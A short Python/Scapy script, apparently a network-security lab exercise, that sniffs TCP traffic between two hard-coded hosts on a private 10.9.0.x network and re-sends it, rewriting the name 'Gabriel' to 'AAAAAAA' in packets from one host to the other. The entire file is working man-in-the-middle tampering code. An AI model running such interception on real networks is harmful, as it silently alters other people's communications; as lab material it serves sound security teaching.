from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6"
MAC_B = "02:42:0a:09:00:06"

NOME = b"Gabriel"
SUBSTITUTO = b"A" * len(
    NOME
)

def spoof_pkt(pkt):
    if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
        newpkt = IP(bytes(pkt[IP]))
        del newpkt.chksum
        del newpkt[TCP].payload
        del newpkt[TCP].chksum

        if pkt[TCP].payload:
            data = pkt[TCP].payload.load
            newdata = data.replace(NOME, SUBSTITUTO)
            send(newpkt / newdata, verbose=False)
            if newdata != data:
                print("Nome substituido: %r -> %r" % (data, newdata))
        else:
            send(newpkt, verbose=False)

    elif pkt[IP].src == IP_B and pkt[IP].dst == IP_A:
        newpkt = IP(bytes(pkt[IP]))
        del newpkt.chksum
        del newpkt[TCP].chksum
        send(newpkt, verbose=False)

f = "tcp and (ether src %s or ether src %s)" % (MAC_A, MAC_B)
sniff(iface="eth0", filter=f, prn=spoof_pkt)
